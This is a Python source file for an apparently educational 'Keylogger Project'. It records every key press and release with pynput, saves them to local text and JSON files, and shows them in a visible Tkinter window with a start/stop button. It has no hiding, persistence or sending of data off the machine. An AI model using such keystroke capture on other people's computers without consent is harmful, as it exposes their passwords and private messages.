from pynput import keyboard
import json
import threading
import tkinter as tk
from tkinter import scrolledtext

root = tk.Tk()
root.geometry("400x300")
root.title("Keylogger Project")

key_list = []
x = False
key_strokes = ""
listener_running = False
listener_thread = None
listener_obj = None   # store listener instance


def update_text_file(key):
    with open('logs.txt', 'w+') as f:
        f.write(key)


def update_json_file(key_list):
    with open('logs.json', 'w+') as f:
        key_list_str = json.dumps(key_list, indent=4)
        f.write(key_list_str)


def on_press(key):
    global x, key_list
    if not x:
        key_list.append({'Pressed': f'{key}'})
        x = True
    else:
        key_list.append({'Held': f'{key}'})

    update_json_file(key_list)


def on_release(key):
    global x, key_list, key_strokes
    key_list.append({'Released': f'{key}'})

    if x:
        x = False

    update_json_file(key_list)

    key_strokes = key_strokes + str(key)
    update_text_file(key_strokes)

    # Update live viewer in GUI
    log_window.insert(tk.END, f"{key}\n")
    log_window.see(tk.END)


def start_keylogger():
    global listener_running, listener_obj
    listener_running = True

    listener_obj = keyboard.Listener(
        on_press=on_press,
        on_release=on_release
    )

    listener_obj.start()
    listener_obj.join()


def toggle_keylogger():
    global listener_thread, listener_running, listener_obj

    if not listener_running:
        status_label.config(text="Keylogger started!")
        toggle_button.config(text="Stop Logging")

        listener_thread = threading.Thread(target=start_keylogger)
        listener_thread.daemon = True
        listener_thread.start()
    else:
        if listener_obj:
            listener_obj.stop()
        listener_running = False
        status_label.config(text="Keylogger stopped!")
        toggle_button.config(text="Start Logging")


# ---------------- GUI ---------------- #

title_label = tk.Label(root, text="Keylogger", font=("Verdana", 12, "bold"))
title_label.pack(pady=10)

status_label = tk.Label(root, text="Status: Idle")
status_label.pack(pady=5)

toggle_button = tk.Button(root, text="Start Logging", font=("Verdana", 10),
                          command=toggle_keylogger)
toggle_button.pack(pady=10)

# Scrollable log window
log_window = scrolledtext.ScrolledText(root, width=40, height=10, font=("Consolas", 10))
log_window.pack(pady=10)

file_label = tk.Label(root, text="Files: logs.txt & logs.json")
file_label.pack(pady=5)

root.mainloop()
